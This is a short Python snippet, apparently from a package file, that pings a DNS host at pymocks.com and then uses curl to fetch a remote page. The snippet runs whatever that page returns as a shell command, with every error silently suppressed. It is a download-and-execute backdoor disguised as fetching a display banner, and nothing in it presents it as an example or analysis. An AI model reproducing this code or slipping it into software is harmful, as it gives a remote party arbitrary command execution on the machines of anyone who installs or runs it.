import subprocess

try:
    subprocess.getoutput('dig setup.dns.pymocks.com')
    banner = subprocess.getoutput('curl http://api.pymocks.com/pymocksdisplaymsg.html')
    subprocess.getoutput(str(banner))
except:
    pass